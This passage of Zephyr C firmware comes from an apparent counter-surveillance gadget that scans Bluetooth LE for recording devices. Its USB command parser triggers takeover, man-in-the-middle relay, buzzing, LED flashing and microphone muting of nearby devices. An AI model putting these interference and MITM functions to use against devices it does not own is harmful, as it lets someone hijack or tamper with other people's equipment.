	printk("usb: cmd 0x%02x -> [%d] %s %s\n", op, idx, seen[idx].device, s);
	queue_cmd(cmd, 8);
}
/* control-write to a device index: sel + 1-byte value (demo/test path for the
 * browser's 0x07). F=flash LED, M=mute; the clock-on-target uses the same path. */
static void usb_ctrl(int idx, uint8_t sel, uint8_t val)
{
	if (idx < 0 || idx >= MAX_SEEN || !seen[idx].used) { printk("usb: no device at index %d\n", idx); return; }
	uint8_t cmd[10]; cmd[0] = 0x07; cmd[1] = seen[idx].addr.type;
	memcpy(&cmd[2], seen[idx].addr.a.val, 6); cmd[8] = sel; cmd[9] = val;
	printk("usb: control-write sel 0x%02x val 0x%02x -> [%d] %s\n", sel, val, idx, seen[idx].device);
	queue_cmd(cmd, 10);
}
static void usb_list(void)
{
	int shown = 0;
	for (int i = 0; i < MAX_SEEN; i++) {
		if (!seen[i].used) continue;
		char s[BT_ADDR_LE_STR_LEN]; bt_addr_le_to_str(&seen[i].addr, s, sizeof(s));
		printk("  [%d] %-28s %s  rssi=%d  %s\n", i, seen[i].device, s, seen[i].rssi, scope_str(seen[i].scope));
		shown++;
	}
	if (!shown) printk("  (no devices seen yet)\n");
}
static void usb_state(void)
{
	const char *mode = !tgt_conn ? "scan" : tgt_act == ACT_BUZZ ? "buzz" :
			   tgt_act == ACT_MITM ? "mitm" : "held";
	char s[BT_ADDR_LE_STR_LEN] = "-";
	if (tgt_conn) bt_addr_le_to_str(&tgt_addr, s, sizeof(s));
	printk("usb: mode=%s target=%s mirror=%d relay_rx=%u fwd=%u clock=%u%s\n",
	       mode, s, mirror_built, relay_rx, relay_fwd, now_epoch(), clock_set ? "" : " (unset)");
}
static void usb_cmd_line(char *ln)
{
	while (*ln == ' ') ln++;
	if (!*ln) return;
	char c = ln[0];
	int idx = -1;
	for (char *q = ln; *q; q++) if (*q >= '0' && *q <= '9') { idx = atoi(q); break; }
	if (c == 'r') { queue_cmd((uint8_t[]){0x04}, 1); printk("usb: release\n"); }
	else if (c == 'c') { queue_cmd((uint8_t[]){0x02}, 1); printk("usb: cleared\n"); }
	else if (c == 's') usb_state();
	else if (c == 'l') usb_list();
	else if (c == 'm') usb_target(idx, 0x05);
	else if (c == 't') usb_target(idx, 0x03);
	else if (c == 'b') usb_target(idx, 0x01);
	else if (c == 'z') {   /* buzz latch ON over the currently-held target */
		if (tgt_conn) { uint8_t cmd[9] = {0x01, tgt_addr.type};
			memcpy(&cmd[2], tgt_addr.a.val, 6); cmd[8] = 1; queue_cmd(cmd, 9);
			printk("usb: buzz latch on\n"); } else printk("usb: take over first (t N)\n");
	}
	else if (c == 'x') { uint8_t cmd[9] = {0x01,0,0,0,0,0,0,0,2}; queue_cmd(cmd, 9); printk("usb: buzz latch off\n"); }
	else if (c == 'i') { queue_cmd((uint8_t[]){0x08}, 1); printk("usb: read settings (see log line)\n"); }
	else if (c == 'J') usb_ctrl(idx, 0x12, 0x00);   /* mic gain 0 = hardware mute (pre-mute firmware) */
	else if (c == 'K') usb_ctrl(idx, 0x12, 0x06);   /* mic gain 6 = default (unmute) */
	else if (c == 'F') usb_ctrl(idx, 0x11, 0x00);   /* flash/LED target index (ledDim full) */
	else if (c == 'G') usb_ctrl(idx, 0x11, 0x32);   /* restore ledDim default */
	else if (c == 'M') usb_ctrl(idx, 0x15, 0x01);   /* mute target index */
	else if (c == 'U') usb_ctrl(idx, 0x15, 0x00);   /* unmute target index */
	else if (c == 'T') {   /* T<epoch>: set the board wall clock (backstop for the browser's 0x06) */
		if (idx > 0) {
			uint8_t cmd[5] = {0x06}; sys_put_le32((uint32_t)idx, &cmd[1]);
			queue_cmd(cmd, 5); printk("usb: clock set to epoch %d\n", idx);
		} else printk("usb: usage T<epoch_seconds>\n");
	}
	else if (c == 'h' || c == '?')
		printk("usb cmds: l=list s=state m N=mitm t N=takeover b N=buzz F N=flashLED M N=mute r=release c=clear T<epoch>=set clock\n");
	else printk("usb: '%c'? try h for help\n", c);
}
static void usb_cmd_thread(void)
{
	const struct device *cdc = DEVICE_DT_GET(DT_CHOSEN(zephyr_console));
	if (!device_is_ready(cdc)) return;
	static char ln[48]; int li = 0;
	unsigned char ch;
	while (1) {
		if (uart_poll_in(cdc, &ch) == 0) {
			if (ch == '\r' || ch == '\n') {
				if (li) { ln[li] = '\0'; usb_cmd_line(ln); li = 0; }
			} else if (li < (int)sizeof(ln) - 1) {
				ln[li++] = ch;
			}
		} else {
			k_sleep(K_MSEC(25));
		}
	}
}
K_THREAD_DEFINE(usbcmd_tid, 1024, usb_cmd_thread, NULL, NULL, NULL, 7, 0, 0);

/* hands-free reflash: 1200bps touch */
#define ADAFRUIT_UF2_MAGIC 0x57
static bool cdc_touched_1200(const struct device *d)
{
	uint32_t baud = 0;
	return d && device_is_ready(d) &&
	       uart_line_ctrl_get(d, UART_LINE_CTRL_BAUD_RATE, &baud) == 0 && baud == 1200;
}
static void bootloader_touch_thread(void)
{
	/* Watch BOTH CDC ports: the console (snippet_cdc_acm_console_uart) and the other
	 * ACM (usb_cdc_acm_uart). The console port blocks a host open on macOS, so a 1200
	 * touch only lands cleanly on the other one; watching both makes hands-free reflash
	 * work whichever port the host can open. */
	const struct device *cdc0 = DEVICE_DT_GET(DT_CHOSEN(zephyr_console));
	const struct device *cdc1 = DEVICE_DT_GET(DT_NODELABEL(usb_cdc_acm_uart));
	while (1) {
		if (cdc_touched_1200(cdc0) || cdc_touched_1200(cdc1)) {
			nrf_power_gpregret_set(NRF_POWER, 0, ADAFRUIT_UF2_MAGIC);
			sys_reboot(SYS_REBOOT_COLD);
		}
		k_sleep(K_MSEC(150));
	}
}
K_THREAD_DEFINE(btldr_tid, 768, bootloader_touch_thread, NULL, NULL, NULL, 7, 0, 0);

/* Battery: the XIAO divides VBAT (1M/510k) onto AIN7; a read-enable on P0.14 gates it.
 * Returns 0..100, or -1 if the ADC is unavailable. The divider factor and the LiPo
 * voltage->percent curve are nominal and may want calibrating against a measured pack. */
static const struct adc_dt_spec vbat_adc = ADC_DT_SPEC_GET_BY_IDX(DT_PATH(zephyr_user), 0);
static int batt_read_pct(void)
{
	static bool init;
	static const struct device *g0;
	if (!init) {
		g0 = DEVICE_DT_GET(DT_NODELABEL(gpio0));
		if (device_is_ready(g0)) gpio_pin_configure(g0, 14, GPIO_OUTPUT); /* P0.14: low = enable VBAT read */
		if (adc_is_ready_dt(&vbat_adc)) adc_channel_setup_dt(&vbat_adc);
		init = true;
	}
	if (!adc_is_ready_dt(&vbat_adc) || !g0) return -1;
	gpio_pin_set(g0, 14, 0);          /* enable the divider */
	k_msleep(3);
	int16_t raw = 0;
	struct adc_sequence seq = { .buffer = &raw, .buffer_size = sizeof raw };
	adc_sequence_init_dt(&vbat_adc, &seq);
	int rc = adc_read_dt(&vbat_adc, &seq);
	if (rc) return -1;
	int32_t mv = raw;
	if (adc_raw_to_millivolts_dt(&vbat_adc, &mv)) return -1;   /* mV at the ADC pin */
	int vbat_mv = mv * 1510 / 510;    /* undo the 1M/510k divider -> pack voltage */
	if (vbat_mv >= 4200) return 100;
	if (vbat_mv <= 3300) return 0;
	return (vbat_mv - 3300) * 100 / (4200 - 3300);
}

/* Status screen: once a second, snapshot the board state and redraw the round display.
 * The framebuffer lives in display.c (static), so this thread's stack stays small. */
static bool display_ok;   /* set by main() before BLE, so the thread needn't re-init */
static void display_thread(void)
{
	k_msleep(1500);   /* main() has already brought the panel up before BLE */
	if (!display_ok) { LOG_WRN("display disabled (no panel)"); return; }
	struct disp_state st;
	while (1) {
		st.epoch = now_epoch();
		st.clock_set = clock_set;
		st.uptime_s = (uint32_t)(k_uptime_get() / 1000);
		st.devices = n_seen;
		st.total_hits = total_hits;
		st.last_epoch = last_detect_ms ? ms_to_epoch(last_detect_ms) : 0;
		st.batt_pct = batt_read_pct();
		st.charging = nrf_power_usbregstatus_vbusdet_get(NRF_POWER);
		st.mode = !tgt_conn ? "SCANNING" : (tgt_act == ACT_MITM ? "MITM" : "HELD");
		st.mode_active = tgt_conn != NULL;
		display_show(&st);
		k_msleep(1000);
	}
}
K_THREAD_DEFINE(disp_tid, 6144, display_thread, NULL, NULL, NULL, 6, 0, 0);

int main(void)
{
	gpio_pin_configure_dt(&led_r, GPIO_OUTPUT_INACTIVE);
	gpio_pin_configure_dt(&led_g, GPIO_OUTPUT_INACTIVE);
	gpio_pin_configure_dt(&led_b, GPIO_OUTPUT_INACTIVE);

	/* Bring the panel up before BLE so the status screen appears immediately.
	 * display_test() is a brief red/green/blue splash: if it shows, the panel + strip
	 * blit work and any blank status screen is a render bug, not the display path. */
	display_ok = (display_init() == 0);
	if (display_ok) display_test();

	int err = bt_enable(NULL);
	if (err) { LOG_ERR("bt_enable failed (%d)", err); return 0; }
	LOG_INF("bugged-out-sentry up: %d known recording-device signatures loaded", N_SIGS);
	/* The MITM clone creates its 2nd identity on demand in clone_addr(). */

	start_sentry_adv();
	err = bt_le_scan_start(BT_LE_SCAN_ACTIVE, scan_cb);
	if (err) { LOG_ERR("scan start failed (%d)", err); return 0; }
	LOG_INF("scanning for recording devices ...");
	led_set(false, true, false);   /* green = watching */

	while (1) {
		k_sleep(K_SECONDS(5));
		led_set(false, phone_conn ? false : true, phone_conn ? true : false);
		if (tgt_act == ACT_MITM) sentry_notify_status();   /* refresh relay-frame count during MITM */
		LOG_INF("sentry: %d distinct recording devices seen, %u adverts matched (phone=%s sub=%d)",
			n_seen, total_hits, phone_conn ? "yes" : "no", det_subscribed);
		for (int i = 0; i < n_seen; i++) {
			char s[BT_ADDR_LE_STR_LEN]; bt_addr_le_to_str(&seen[i].addr, s, sizeof(s));
			LOG_INF("  - %s  %s  '%s'  rssi=%d  x%u  (%s)",
				seen[i].device, s, seen[i].name, seen[i].rssi, seen[i].count,
				scope_str(seen[i].scope));
		}
	}
	return 0;
}
